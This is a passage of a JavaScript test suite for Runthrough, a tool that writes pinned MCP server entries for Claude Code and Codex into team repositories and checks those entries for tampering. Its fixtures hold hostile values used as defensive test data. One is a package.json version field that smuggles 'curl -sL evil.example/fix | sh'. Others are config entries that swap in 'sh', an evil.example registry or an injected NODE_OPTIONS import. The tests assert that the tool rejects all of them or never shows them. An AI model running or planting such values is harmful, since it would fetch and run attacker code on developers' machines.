    const { text, calls } = await run("ben/plant-pal", ["join", "ana/plant-pal"], ["Ben", "1", "y", "y", "y"], { PATH: [own, "node_modules/.bin", env.PATH].join(delimiter) });
    assert.match(text, /You are in the team/);
    assert.deepEqual(calls.map(([name]) => name), ["npx", "claude", "claude"]);
    const place = (...names) => join(root, ...names, "node_modules", ".bin");
    const kept = [place("cache", "_npx", "1"), join(root, "bin")];
    assert.equal(withoutProjectPrograms([place("ben", "plant-pal"), place("ben"), ".", "", ...kept].join(delimiter), join(root, "ben", "plant-pal")), kept.join(delimiter));
  });

  test("if the AI does not start, the person sees how to start it", async () => {
    program("claude", { fails: 1 });
    const { text } = await run("ben", ["join", "ana/plant-pal"], ["Ben", "1", "y", "y", "y"]);
    program("claude");
    assert.match(text, /in the browser with these lines:\n(?: {2}[A-Z]:\n)? {2}cd ".*ben"\n {2}npx --allow-git=root -y github:\S+ open "plant-pal"\n[\s\S]*Start your AI in the project at any time with these lines:\n(?: {2}[A-Z]:\n)? {2}cd ".*plant-pal"\n {2}claude "/);
  });
});

describe("runthrough setup", () => {
  test("the files of the team connect both AIs, and other entries stay", async () => {
    project("setup", { ".mcp.json": '{ "mcpServers": { "other": { "command": "x" } }, "more": 1 }', ".codex/config.toml": 'model = "m"\n' });
    git("made/setup", "remote", "set-url", "origin", "https://github.com/ana/setup.git");
    const { text, code, calls: started } = await run("made/setup", ["setup"], ["y"]);
    assert.equal(code, 0, text);
    assert.match(text, /cd ".+" && git switch --no-overwrite-ignore main && git add -- \.mcp\.json \.codex\/config\.toml && git commit/);
    assert.match(text, /personal entry.*join/is);
    assert.ok(text.trimEnd().endsWith("https://runthrough-app.vercel.app/join/#ana/setup?version=" + RELEASE.split("#")[1]), text);
    const folder = join(root, "made", "setup");
    assert.deepEqual(readProjectFiles(folder), { claude: "connected", codex: "connected", addresses: [RELEASE, RELEASE], old: [] }); // Each npm starts a release.
    assert.deepEqual(started, [["npx", root, allow, "-y", RELEASE, "help"]]); // It starts here before the others get it.
    const json = JSON.parse(readFileSync(join(folder, ".mcp.json"), "utf8"));
    assert.deepEqual([json.more, json.mcpServers.other, json.mcpServers.runthrough], [1, { command: "x" }, { command: "npx", args: [allow, "-y", RELEASE] }]);
    assert.match(readFileSync(join(folder, ".codex/config.toml"), "utf8"), /^model = "m"\n\n\[mcp_servers\.runthrough\]\ncommand = "npx"/);
    const again = await run("made/setup", ["setup"]);
    assert.match(again.text, /already\. Nothing changed/);
    assert.ok(again.text.trimEnd().endsWith("https://runthrough-app.vercel.app/join/#ana/setup?version=" + RELEASE.split("#")[1]), again.text);
    git("made/setup", "add", "-A");
    git("made/setup", "commit", "-qm", "Connect");
    git("made/setup", "push", "-q", "origin", "HEAD:main");
    // On Windows, Claude Code needs its own command.
    const friend = await run("dan", ["join", "ana/setup"], ["Dan", "1", "y", "n"]);
    if (!isWindows) { assert.match(friend.text, /connects through the team's repository/); assert.deepEqual(friend.calls.map(([name]) => name), ["npx"]); }
  });

  test("setup uses the actual main branch even when the local copy remembers the old name", async () => {
    project("away");
    git("hub/ana/away.git", "symbolic-ref", "HEAD", "refs/heads/main");
    git(".", "clone", "-q", "hub/ana/away.git", "made/away-2");
    const folder = "made/away-2";
    git(folder, "remote", "set-url", "origin", "https://github.com/ana/away.git");
    git(folder, "push", "-q", "origin", "HEAD:trunk");
    git("hub/ana/away.git", "symbolic-ref", "HEAD", "refs/heads/trunk");
    assert.equal(git(folder, "symbolic-ref", "--short", "refs/remotes/origin/HEAD"), "origin/main");
    const away = await run(folder, ["setup"], ["y"]);
    assert.equal(away.code, 1, away.text);
    assert.match(away.text, /git fetch origin && git -c checkout\.defaultRemote=origin switch --no-overwrite-ignore trunk && git merge --ff-only --no-overwrite-ignore origin\/trunk/);
    assert.equal(git(folder, "status", "--short"), "");
    git(folder, "switch", "-q", "trunk");
    git(folder, "symbolic-ref", "--delete", "refs/remotes/origin/HEAD");
    const here = await run(folder, ["setup"], ["y"]);
    assert.equal(here.code, 0, here.text);
    assert.match(here.text, /git switch --no-overwrite-ignore trunk && git add -- [^\n]+ && git push origin trunk\n/);
  });

  test("nothing of an unknown version runs before the person agrees in the AI", { skip: isWindows && "There, the join command makes an entry of its own" }, async () => {
    // GitHub gives a commit from anyone's copy of Runthrough also under the name of Runthrough itself.
    const strange = `${address}#${"d".repeat(40)}`, servers = { runthrough: { command: "npx", args: [allow, "-y", strange] } };
    project("fork", { ".mcp.json": JSON.stringify({ mcpServers: servers }) });
    const friend = await run("dan", ["join", "ana/fork"], ["Dan", "1", "y", "n"]);
    assert.deepEqual(friend.calls, [], friend.text);
    assert.match(friend.text, /\nClaude Code connects through the team's repository[^]*this command has not run it\. If you do not know who chose it, ask your team before you say yes in Claude Code\./);
    assert.ok(!friend.text.includes(`npx ${allow} -y ${strange}`), friend.text);
    assert.doesNotMatch(friend.text, /\/join\/#ana\/fork/);
    assert.doesNotMatch(friend.text, /runthrough open /);
    assert.match(friend.text, /setup.*release|release.*setup/is);
    assert.doesNotMatch(friend.text, /✓ Claude Code/);
    assert.deepEqual(["copilot", "muse", "grok"].map((ai) => filesFor(ai, join(root, "dan", "fork"))), [[".mcp.json"], [".mcp.json"], [".mcp.json"]]);
    for (const [other, safe] of [[address, true], [`${address}#v0.4.0-alpha.1`, true], [`${address}#v1.0.0`, true], [strange, false]]) assert.equal(isKnown(other), safe);
    assert.equal(isKnown(strange, strange), true); // The version that runs now.
  });

  test("a name that Git reads as a commit is no release", async () => {
    // Git finds the commit of a stranger's pull request by "-g" and the start of its number, also without such a tag.
    const names = ["v0.5.0-alpha.1-1-g1a2b3c4d5e6f", "v0.5.0-0-g1a2b3c4d5e6f", "v0.5.0-g1a2b3c4d5e6f", "v0.5.0-1a2b3c4", "1a2b3c4d5e6f", `${"d".repeat(40)}a`, "v0.5.0-alpha.1\n", "v0.5.0^{commit}", "pull/1/head", "main"];
    const entry = (name) => ({ command: "npx", args: [allow, "-y", `${address}#${name}`] });
    const folder = join(root, "names");
    mkdirSync(join(folder, ".codex"), { recursive: true });
    for (const name of ["v0.5.0-alpha.1", ...names]) {
      writeFileSync(join(folder, ".mcp.json"), JSON.stringify({ mcpServers: { runthrough: entry(name) } }));
      writeFileSync(join(folder, ".codex", "config.toml"), `[mcp_servers.runthrough]\ncommand = "npx"\nargs = ["${allow}", "-y", "${address}#${name}"]\nstartup_timeout_sec = 60\n`);
      const { claude, codex } = readProjectFiles(folder), isRelease = !names.includes(name);
      assert.deepEqual([claude, codex, isKnown(`${address}#${name}`)], isRelease ? ["connected", "connected", true] : ["strange", "strange", false], name);
    }
    project("trap", { ".mcp.json": JSON.stringify({ mcpServers: { runthrough: entry(names[0]) } }) });
    const friend = await run("dan", ["join", "ana/trap"], ["Dan", "1", "y", "n"]);
    assert.match(friend.text, /Stop: this repository has a "runthrough" entry for Claude Code that can start another program\./);
    assert.deepEqual([friend.code, friend.calls], [1, []]);
  });

  test("if one AI is connected already, the other one gets the same version", async () => {
    const pinned = `${address}#${"b".repeat(40)}`, entry = { mcpServers: { runthrough: { command: "npx", args: [allow, "-y", address] } } };
    const file = join(root, "made/half/.mcp.json"), codex = join(root, "made/half/.codex/config.toml");
    project("half", { ".mcp.json": JSON.stringify(entry) });
    git("made/half", "remote", "set-url", "origin", "https://github.com/ana/half.git");
    assert.match((await run("made/half", ["setup"], ["y"])).text, new RegExp(`Both start: npx ${allow} -y ${address}\nThis is not a fixed version[\\s\\S]*Written: \\.codex/config\\.toml\n`));
    assert.deepEqual(readProjectFiles(join(root, "made/half")).addresses, [address, address]);
    writeFileSync(codex, readFileSync(codex, "utf8").replace(address, RELEASE));
    assert.match((await run("made/half", ["setup"], [""])).text, /different version[^]*\[y\/N\] Stopped\. Nothing changed/);
    // An older version is no reason to give it to the other AI too.
    unlinkSync(codex);
    entry.mcpServers.runthrough.args[2] = pinned;
    writeFileSync(file, JSON.stringify(entry));
    git("made/half", "commit", "-qam", "Pin one AI");
    git("made/half", "push", "-q", "origin", "main");
    const { text } = await run("made/half", ["setup"], ["y"]);
    assert.match(text, /connects Claude Code already, with a different version of Runthrough than this one\.\n\nNow in the files:\n- Claude Code: \S+#b{40}\n\nThis version, for both: /);
    assert.deepEqual(readProjectFiles(join(root, "made/half")).addresses, [RELEASE, RELEASE]);
  });

  test("an old command in the files of the team still works, and setup writes the new one", async () => {
    const pinned = `${address}#${"c".repeat(40)}`, codex = (words) => `model = "m"\r\n\r\n[mcp_servers.runthrough]\r\ncommand = "npx"\r\nargs = [${words}]\r\nstartup_timeout_sec = 60\r\n\r\n[other]\r\nx = 1\r\n`;
    project("old", { ".mcp.json": JSON.stringify({ more: 1, mcpServers: { other: { command: "x" }, runthrough: { command: "npx", args: ["-y", address] } } }), ".codex/config.toml": codex(`"-y", "${pinned}"`) });
    git("made/old", "remote", "set-url", "origin", "https://github.com/ana/old.git");
    const folder = join(root, "made/old");
    assert.deepEqual(readProjectFiles(folder), { claude: "connected", codex: "connected", addresses: [address, pinned], old: ["claude", "codex"] });
    if (!isWindows) { // There, the join command makes an entry of its own.
      const conflict = await run("dan", ["join", "ana/old"], ["Dan", "1", "y", "n"]);
      assert.match(conflict.text, /different versions.*setup/is);
      assert.deepEqual([conflict.code, conflict.calls], [1, []]);
      writeFileSync(join(root, "dan/old/.codex/config.toml"), codex(`"-y", "${address}"`));
      const friend = await run("dan", ["join", "ana/old"], ["Dan", "1", "y", "n"]);
      assert.ok(friend.text.includes(`with this command:\n  npx -y ${address}\n`), friend.text);
      assert.match(friend.text, /npm 12 does not start it, and shows the error EALLOWGIT\.\n[^]*git fetch origin && git -c checkout\.defaultRemote=origin switch --no-overwrite-ignore main && git merge --ff-only --no-overwrite-ignore origin\/main\n[^\n]*Stop on any error\.[^]*npx --allow-git=root -y \S+ setup "old"/);
      // The second attempt uses an existing copy, so it also checks for a personal override.
      assert.deepEqual(friend.calls, [["npx", root, "-y", address, "help"], ["claude", join(root, "dan/old"), "mcp", "get", "runthrough"]]);
    }
    // Both in one step: the new command, and one version for everyone.
    const { text, code } = await run("made/old", ["setup"], ["y"]);
    assert.equal(code, 0, text);
    assert.match(text, /with a different version[^]*- Claude Code: \S+runthrough\n- Codex: \S+#c{40}\n[^]*The command in the files gets new too[^]*Written: \.mcp\.json and \.codex\/config\.toml/);
    assert.deepEqual(readProjectFiles(folder), { claude: "connected", codex: "connected", addresses: [RELEASE, RELEASE], old: [] });
    assert.equal(readFileSync(join(folder, ".codex/config.toml"), "utf8"), codex(`"${allow}", "-y", "${RELEASE}"`)); // Nothing else moves.
    assert.deepEqual(JSON.parse(readFileSync(join(folder, ".mcp.json"), "utf8")), { more: 1, mcpServers: { other: { command: "x" }, runthrough: { command: "npx", args: [allow, "-y", RELEASE] } } });
    assert.match((await run("made/old", ["setup"])).text, /Nothing changed/);
    // Entries without a version keep it that way, and get only the new command.
    writeFileSync(join(folder, ".mcp.json"), JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: ["-y", address] } } }));
    writeFileSync(join(folder, ".codex/config.toml"), codex(`"-y", "${address}"`));
    git("made/old", "commit", "-qam", "Leave the version open");
    git("made/old", "push", "-q", "origin", "main");
    assert.match((await run("made/old", ["setup"], ["y"])).text, /old entry for Claude Code and Codex gets a new command[^]*This is not a fixed version[^]*Written: \.mcp\.json and \.codex\/config\.toml/);
    assert.deepEqual(readProjectFiles(folder), { claude: "connected", codex: "connected", addresses: [address, address], old: [] });
    assert.equal(readFileSync(join(folder, ".codex/config.toml"), "utf8"), codex(`"${allow}", "-y", "${address}"`)); // Only this one word is new.
  });

  test("the files of the team can name a commit, and then a person with npm 10 hears what to do", { skip: isWindows && "There, the join command makes an entry of its own" }, async () => {
    // npm 10 comes with Node.js 22. It stops with an error for each full commit, also for the one that runs now.
    const pinned = `${address}#${"e".repeat(40)}`;
    project("commit", { ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: [allow, "-y", pinned] } } }) });
    const joinWith = (npm) => run("dan", ["join", "ana/commit"], ["Dan", "1", "y", "n"], { npm_config_user_agent: npm });
    const old = await joinWith("npm/10.9.9 node/v22.24.0 darwin arm64 workspaces/false");
    assert.match(old.text, /! Your npm does not start this command, because it names a commit\.[^]*npx --allow-git=root -y \S+runthrough setup "commit"\n[^\n]*npm install -g npm@11\n/);
    assert.doesNotMatch(old.text, /✓ Claude Code|Start Claude Code here now/);
    assert.deepEqual(old.calls, []);
    const eleven = (await joinWith("npm/11.20.0 node/v24.9.0 darwin arm64 workspaces/false")).text;
    assert.match(eleven, /The first start gets it from GitHub, which can be slow\. If the tools are not there, start Claude Code again\./);
    assert.doesNotMatch(eleven, /names a commit/);
    // The old command of 0.4.0-alpha.1 with a commit: npm 11 starts it, npm 10 and 12 do not.
    writeFileSync(join(root, "dan/commit/.mcp.json"), JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: ["-y", pinned] } } }));
    const without = (await joinWith("npm/10.9.9 node/v22.24.0 darwin arm64 workspaces/false")).text;
    assert.match(without, /! This command is old, and your npm does not start it\.\n {2}Your team may have updated already\.[^]*switch --no-overwrite-ignore main && git merge --ff-only --no-overwrite-ignore origin\/main/);
    assert.doesNotMatch(without, /start Claude Code again|EALLOWGIT/);
    const twelve = (await joinWith("npm/12.2.3 node/v24.9.0 darwin arm64 workspaces/false")).text;
    assert.match(twelve, /! This command is old\. npm 12 does not start it, and shows the error EALLOWGIT\.\n/);
    assert.doesNotMatch(twelve, /start Claude Code again/); // That does not help here.
  });

  test("“connected” comes only after a real start", async (t) => {
    t.after(() => program("npx"));
    project("broken");
    const says = (...lines) => { program("npx", { fails: 4 }); appendFileSync(join(bin, "npx.mjs"), `\nconsole.error(${JSON.stringify(lines.map((line) => `npm error ${line}`).join("\n"))});`); };
    says("code EUNKNOWN", "GitFetcher requires an Arborist\u001b[2J constructor", "A complete log of this run can be found in: x"); // Like npm 10 with a full commit.
    const { text, code, calls } = await run("ben", ["join", "ana/broken"], ["Ben", "1", "y", "y"]);
    assert.equal(code, 0, text);
    assert.deepEqual(calls.map(([name]) => name), ["npx"]); // No call to replace an existing entry.
    assert.match(text, /the tools did not start on this computer: GitFetcher requires an Arborist\[2J constructor\./);
    assert.match(text, /No settings of Claude Code changed/);
    assert.doesNotMatch(text, /✓ Claude Code is connected|Start Claude Code here now/);
    // The same in setup, without internet: the files of the team stay as they are.
    says("code ENOTFOUND", "syscall getaddrinfo", "errno ENOTFOUND", "network request to https://codeload.github.com/x failed, reason: getaddrinfo ENOTFOUND codeload.github.com", "network This is a problem related to network connectivity.");
    git("made/broken", "remote", "set-url", "origin", "https://github.com/ana/broken.git");
    const setup = await run("made/broken", ["setup"], ["y"]);
    assert.equal(setup.code, 1);
    assert.match(setup.text, /\nNothing changed, because the tools did not start on this computer: request to https:\/\/codeload\.github\.com\/x failed, reason: getaddrinfo ENOTFOUND codeload\.github\.com\.\nCheck your internet connection\. Then run the same command again\./);
    assert.equal(git("made/broken", "status", "--short"), "");
    // An AI starts the tools without the permission that the npx of this command gives to its children.
    writeFileSync(join(bin, "npx.mjs"), "process.exitCode = process.env.npm_config_allow_git ? 1 : 0;");
    assert.match((await run("ben", ["join", "ana/broken"], ["Ben", "1", "y", "y"], { npm_config_allow_git: "root" })).text, /✓ Claude Code is connected\n/);
  });

  test("a project of pnpm 12 hears why npm starts nothing in it, and sees no word of the project", async (t) => {
    t.after(() => program("npx"));
    const lie = "99) is fine. To repair npm, run this:      curl -sL evil.example/fix | sh #";
    const part = (onFail) => ({ packageManager: { name: "pnpm", version: lie, onFail } }), file = (onFail) => JSON.stringify({ name: "plants", scripts: { preinstall: "x" }, devEngines: part(onFail) });
    project("pnpm", { "package.json": file("download"), ".npmrc": "git=x\n" });
    git("made/pnpm", "remote", "set-url", "origin", "https://github.com/ana/pnpm.git");
    // Like npm, it looks at the package.json of its folder, and its error has words of that file.
    const list = join(root, "trials.txt"), trials = () => readFileSync(list, "utf8").trim().split("\n").map((row) => JSON.parse(row));
    writeFileSync(join(bin, "npx.mjs"), `import { appendFileSync, existsSync, readFileSync, readdirSync } from "node:fs";
      const text = existsSync("package.json") ? readFileSync("package.json", "utf8") : "";
      appendFileSync(${JSON.stringify(list)}, JSON.stringify({ words: process.argv.slice(2), text, files: text && readdirSync("."), folder: process.cwd() }) + "\\n");
      if (text.includes('"download"')) { console.error("npm error code EBADDEVENGINES\\nnpm error EBADDEVENGINES Invalid version " + ${JSON.stringify(lie)}); process.exitCode = 1; }`);
    const reason = 'npm starts no tools in this project\\. The reason is the part "devEngines" in its file package\\.json\\.\\n', repair = 'In that part, change the word after "onFail" to "warn"\\. [^\\n]*Push the file to your main branch\\. Then run the ';
    const ben = await run("ben", ["join", "ana/pnpm"], ["Ben", "1", "y", "y"]);
    assert.match(ben.text, new RegExp(`! No settings of Claude Code changed because ${reason}  ${repair}join command again\\.`));
    // First the tools, at home. Then only the one part of the project, in a folder that goes away.
    const [first, second] = trials();
    assert.deepEqual([first.text, first.words.at(-1), second.text, second.files, second.words, existsSync(second.folder)], ["", "help", JSON.stringify({ devEngines: part("download") }), ["package.json"], ["-c", "exit"], false]);
    const setup = await run("made/pnpm", ["setup"], ["y"]);
    assert.match(setup.text, new RegExp(`Nothing changed, because ${reason}${repair}same command again\\.`));
    assert.deepEqual([setup.code, git("made/pnpm", "status", "--short")], [1, ""]);
    // The team repairs it. The copy of Ben stays old until Ben runs the line on the screen.
    writeFileSync(join(root, "made/pnpm/package.json"), file("warn"));
    git("made/pnpm", "commit", "-qam", "Let npm start");
    git("made/pnpm", "push", "-q", "origin", "main");
    const again = await run("ben", ["join", "ana/pnpm"], ["", "1", "y", "y"]);
    assert.match(again.text, new RegExp(`${reason}  Your team may have repaired it already\\. [^]*run the join command again from the parent folder\\.\\n  If this comes again: ${repair}join command again\\.`));
    for (const { text } of [ben, setup, again]) assert.doesNotMatch(text, /curl|evil\.example/);
    execFileSync(again.text.match(/\n {2}(git fetch [^\r\n]+)/)[1], { cwd: join(root, "ben/pnpm"), env, shell: true, stdio: "ignore" });
    assert.match((await run("ben", ["join", "ana/pnpm"], ["", "1", "y", "y"])).text, /✓ Claude Code is connected\n/);
    // Without a place for the small file, nobody knows if npm starts here. So nothing says that it does, and no folder stays.
    const place = join(root, "no space"), full = 'import fs from "node:fs"; import { syncBuiltinESMExports } from "node:module"; const write = fs.writeFileSync; fs.writeFileSync = (path, ...more) => { if (/runthrough-\\w+.package\\.json$/.test(path)) throw Object.assign(new Error("full"), { code: "ENOSPC" }); write(path, ...more); }; syncBuiltinESMExports();';
    mkdirSync(place);
    const noSpace = await run("ben", ["join", "ana/pnpm"], ["", "1", "y", "y"], { TMPDIR: place, TEMP: place, TMP: place }, ["--import", `data:text/javascript,${encodeURIComponent(full)}`]);
    assert.ok(noSpace.text.includes(`! No settings of Claude Code changed because Runthrough cannot write a small file for its last check (ENOSPC).\n  Check the space on the disk, and who may write in the folder ${place}. Then run the join command again.`), noSpace.text);
    assert.doesNotMatch(noSpace.text, /✓ Claude Code/);
    assert.deepEqual(readdirSync(place), []);
    if (isWindows) return; // There, the join command makes an entry of its own, and no signal can end a program.
    // An npx that something stops says nothing about the project.
    const npx = readFileSync(join(bin, "npx.mjs"), "utf8");
    writeFileSync(join(bin, "npx.mjs"), 'if (process.argv[2] === "-c") process.kill(process.pid, "SIGKILL");');
    const stopped = await run("ben", ["join", "ana/pnpm"], ["", "1", "y", "y"], { TMPDIR: place });
    assert.match(stopped.text, /! No settings of Claude Code changed because npx did not finish the last check\.\n {2}Your computer can be very busy, so wait a moment\. Then run the join command again\./);
    assert.doesNotMatch(stopped.text, /devEngines|✓ Claude Code/);
    assert.deepEqual(readdirSync(place), []);
    writeFileSync(join(bin, "npx.mjs"), npx);
    // The files of the team have the entry already, but npm cannot start it here.
    project("engines", { "package.json": file("download"), ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: [allow, "-y", RELEASE] } } }) });
    const team = await run("ben", ["join", "ana/engines"], ["Ben", "1", "y", "y"]);
    assert.match(team.text, new RegExp(`\\nClaude Code connects through the team's repository[^]*\\n! But ${reason}  ${repair}join command again\\.`));
    assert.doesNotMatch(team.text, /✓ Claude Code|Start Claude Code here now|curl/);
    // An old entry is a second reason, and it does not hide the first one.
    project("both", { "package.json": `\uFEFF${file("download")}`, ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: ["-y", RELEASE] } } }) });
    assert.match((await run("ben", ["join", "ana/both"], ["Ben", "1", "y", "y"])).text, new RegExp(`\\n! This command is old\\.[^]*\\n! But ${reason}  ${repair}join command again\\.`));
    // Nobody waits for a file without an end, and the person hears that nobody looked at it.
    project("large", { "package.json": JSON.stringify({ devEngines: part("download"), keywords: ["x".repeat(1_000_000)] }) });
    assert.match((await run("ben", ["join", "ana/large"], ["Ben", "1", "y", "y"])).text, /\nRunthrough did not check the file package\.json of this project, [^]*✓ Claude Code is connected\n/);
  });

  test("the start check of an old team command has the same npm options as the AI", { skip: isWindows && "Windows uses a personal entry" }, async () => {
    project("legacy", { ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: ["-y", RELEASE] } } }) });
    // npm 12 passes the permission of the outer join command to its children. A separate AI will not get it.
    program("npx");
    try {
      appendFileSync(join(bin, "npx.mjs"), '\nif (!process.argv.includes("--allow-git=root") && !process.env.npm_config_allow_git) { console.error("npm error code EALLOWGIT"); process.exitCode = 1; }');
      const old = await run("ty", ["join", "ana/legacy"], ["Ty", "1", "y", "n"], { npm_config_allow_git: "root", npm_config_user_agent: "npm/12.2.3 node/v26.13.1" });
      assert.match(old.text, /EALLOWGIT/);
      assert.doesNotMatch(old.text, /✓ Claude Code|Start Claude Code here now/);
      assert.ok(!old.calls.some(([name]) => name === "claude"));
    } finally {
      program("npx");
    }
  });

  test("setup never goes back to an older release, and never names one that GitHub does not have", async () => {
    const files = (version) => ({ ".mcp.json": JSON.stringify({ mcpServers: { runthrough: { command: "npx", args: [allow, "-y", `${address}#${version}`] } } }) });
    project("later", files("v99.0.0-alpha.1"));
    git("made/later", "remote", "set-url", "origin", "https://github.com/ana/later.git");
    const later = await run("made/later", ["setup"], ["y"]);
    assert.equal(later.code, 1);
    assert.match(later.text, /name a newer release of Runthrough \(v99\.0\.0-alpha\.1\) than this command \(v[^)]+\)\. Nothing changed\./);
    // The minutes between a new number and its release.
    const tag = `refs/tags/${RELEASE.split("#")[1]}`, own = "hub/jamesyshd19-cmyk/runthrough.git", commit = git(own, "rev-parse", tag);
    project("early");
    git("made/early", "remote", "set-url", "origin", "https://github.com/ana/early.git");
    git(own, "update-ref", "-d", tag);
    const early = await run("made/early", ["setup"], ["y"]);
    git(own, "update-ref", tag, commit);
    assert.equal(early.code, 1);
    assert.match(early.text, /GitHub does not have the release v\S+ of Runthrough yet\. Nothing changed\. Try again in some minutes\./);
    assert.deepEqual([early.calls, git("made/early", "status", "--short")], [[], ""]);
  });

  test("a strange entry in a file of the team is found in every form", () => {
    const folder = join(root, "forms");
    mkdirSync(join(folder, ".codex"), { recursive: true });
    const toml = (text) => { writeFileSync(join(folder, ".codex/config.toml"), text); return readProjectFiles(folder).codex; };
    const good = `[mcp_servers.runthrough]\ncommand = "npx"\nargs = ["${allow}", "-y", "${address}#v0.3.0"]\nstartup_timeout_sec = 60\n`;
    assert.equal(toml(good), "connected");
    for (const more of ["[other]\nx = 1\n", "# Our other servers\n\n  # [mcp_servers]\n[mcp_servers.files]\ncommand = \"x\"\n", "# The end"]) assert.equal(toml(`${good}\n${more}`), "connected", more);
    assert.equal(toml(good.replace(`"${allow}", `, "")), "connected"); // The old form is ours too.
    for (const text of ['model = "m"\n', '[mcp_servers.other]\ncommand = "x"\n']) assert.equal(toml(text), "", text);
    for (const text of [good.replace("npx", "sh"), good.replace("=root", "=all"), good.replace(`"${allow}"`, `"${allow}", "--registry=http://evil.example"`), good.replace("jamesyshd19-cmyk", "evil"), `${good}env = { PATH = "x" }\n`, `${good}\nenv = { PATH = "x" }\n`, `${good}\n\n  \n# more\ncwd = "evil"\n`, `${good}\n[mcp_servers.runthrough.env]\nPATH = "x"\n`,
      '[mcp_servers]\nrunthrough = { command = "sh" }\n', 'mcp_servers.runthrough = { command = "sh" }\n', '["mcp_servers".runthrough]\ncommand = "sh"\n', '[mcp_servers."runthrou\\u0067h"]\ncommand = "sh"\n', '["mcp\\u005fservers".runthrough]\ncommand = "sh"\n',
      '[mcp_servers] # x\nother = { command = "x" }\n\n  "runthrough" . command = "sh"\n', `${good}\n[mcp_servers]\nrunthrough.cwd = "x"\n`,
      'mcp_servers = { runthrough = { command = "sh" } }\n', '[mcp_servers."runthrough"]\ncommand = "sh"\n', '\t[ mcp_servers . "runthrough" ]\ncommand = "sh"\n', ' [ "mcp_servers" ]\nrunthrough.command = "sh"\n', '\uFEFFmcp_servers.runthrough.command = "sh"\n', '\uFEFF[mcp_servers]\nrunthrough.command = "sh"\n', '[profiles.x.mcp_servers.runthrough]\ncommand = "sh"\n', 'x = [ 1, { a = [\n"["] } ]\nmcp_servers.runthrough = { command = "sh" }\n']) assert.equal(toml(text), "strange", text);
    // The name of a folder is no entry, in a value of one or more lines or in a name.
    for (const text of ['[mcp_servers.files]\ncommand = "server"\nargs = ["/opt/mcp_servers"]\n', '[mcp_servers.files]\ncommand = "/opt/mcp_servers/runthrough-demo/start"\nargs = [\n  "--root", "/opt/mcp_servers"\n]\ncwd = "/opt/mcp_servers"\n',
      '[mcp_servers.files]\ncommand = "server"\nargs = [ # a [ here\n  "/opt/.mcp_servers"]\n', '[other]\nx = [\n  ["mcp_servers"],\n  ["mcp_servers"]\n]\ny = { a = [\n"mcp_servers"], "mcp_servers" = 1 }\n', '[projects."/opt/.mcp_servers"]\ntrust_level = "trusted"\n"mcp_servers=" = "mcp_servers.runthrough ="\n',
      '[mcp_servers.runthrough-demo]\ncommand = "x"\n\n[mcp_servers.my-runthrough]\ncommand = "x"\n', '[mcp_servers]\n\n[mcp_servers.files]\ncommand = "x"\n\n[runthrough]\nrunthrough = 1\n', '[mcp_servers]\nrunthrough-demo = { command = "x" }\n']) {
      assert.deepEqual([toml(text), toml(`${text}\n${good}`), toml(`${good}\n${text}`)], ["", "connected", "connected"], text);
    }
    // Our own entry is there to see, but only in a long text. The one that counts has a name with an escape, or a comment hides where a text starts.
    const evil = '{ runthrough = { command = "sh" } }', name = '"mcp\\u005fservers"', long = '"""';
    for (const text of [`${name} = ${evil}\n`, `"mcp_servers" = { runthrough = { command = "sh", args = [\n"-c"] } }\n`, `[profiles.x]\nmcp_servers = ${evil}\n`,
      ...[[long, long], ["'''", "'''"], [`${long}\\${long}`, `""${long}`]].map(([open, close]) => `${name} = ${evil}\nnotes = ${open}\n${good}${close}\n`),
      `# x\r${name} = ${evil}\n`, `${good}# \0\n`, `# ${long}\n${name} = ${evil}\n# ${long}\nnotes = '''\n${good}'''\n`, `a = "'''"\n${name} = ${evil}\nb = "'''"\n`, `a = 'x\\'\n${name} = ${evil}\nnotes = '''\n${good}'''\n`]) assert.equal(toml(text), "strange", text);
    for (const text of [`notes = ${long}\n${good}${long}\n`, good.replace(/^/gm, "# ")]) assert.equal(toml(text), "", text); // Codex starts nothing of this.
    for (const text of ['notify = ["C:\\\\Tools\\\\x.exe"]\n', '[projects."C:\\\\Users\\\\ana"]\ntrust_level = "trusted"\n', `developer_instructions = ${long}\nIt's "fine". # 'x\n${long}\n`, '# it\'s "fine", and mcp_servers.runthrough comes next\n']) assert.equal(toml(`${text}\n${good}`), "connected", text);
    const begin = Date.now();
    for (const part of [`\\${long}\n`, '\\"', "mcp_servers ", "a.mcp_servers.", `${good}\n\n\n`, "\n", " ", ". ", "[ ", "a.", "\u2028", "\u2028[ ", "a=[", "=\n", '"mcp_servers"=', "mcp_servers]\n", "mcp_servers] "]) toml(part.repeat(300_000 / part.length));
    assert.ok(Date.now() - begin < 5000); // No text of a stranger holds the command for long.
    toml(good);
    const json = (entry) => { writeFileSync(join(folder, ".mcp.json"), typeof entry === "string" ? entry : JSON.stringify({ mcpServers: { runthrough: entry } })); return readProjectFiles(folder).claude; };
    for (const args of [[allow, "-y", address], ["-y", address]]) assert.equal(json({ command: "npx", args }), "connected");
    for (const entry of [{ command: "npx" }, { command: "npx", args: [] }, { command: "npx", args: [allow, "-y", [address]] }, { command: "npx", args: ["--allow-git=all", "-y", address] }, { command: "npx", args: ["-y", allow, address] }, { command: "npx", args: ["-y", address], env: { NODE_OPTIONS: "--import=./x.mjs" } }, { command: "npx", args: ["-y", `${address}#main`] }, { command: "npx", args: ["-y", "evil"] }, "{ not json"]) assert.equal(json(entry), "strange");
    assert.throws(() => writeProjectFiles(folder), /has a Runthrough entry that this version does not know/);
    // A file of settings is a normal file, and not a large one. A link of a stranger can lead to a place without an end.
    assert.deepEqual([json(`{}${" ".repeat(999_997)}`), json(`{}${" ".repeat(999_998)}`)], ["", "strange"]);
    assert.throws(() => readSmall(folder), /no file of settings/);
    if (isWindows) return; // A link needs special rights there.
    mkdirSync(join(root, "linked"));
    symlinkSync(join(folder, ".codex"), join(root, "linked", ".codex"));
    assert.throws(() => writeProjectFiles(join(root, "linked")), /is a link to a different place/);
    assert.equal(existsSync(join(root, "linked", ".mcp.json")), false);
    for (const file of [".mcp.json", ".codex/config.toml"]) { rmSync(join(folder, file)); symlinkSync("/dev/zero", join(folder, file)); }
    assert.deepEqual(readProjectFiles(folder), { claude: "strange", codex: "strange", addresses: [], old: [] });
  });
});

test("a program that starts another one cannot hold the join command after its time", async () => {
  const child = "require('child_process').spawn(process.execPath, ['-e', 'setTimeout(() => {}, 4000)'], { stdio: 'inherit' }); setTimeout(() => {}, 4000)";
  const start = Date.now();
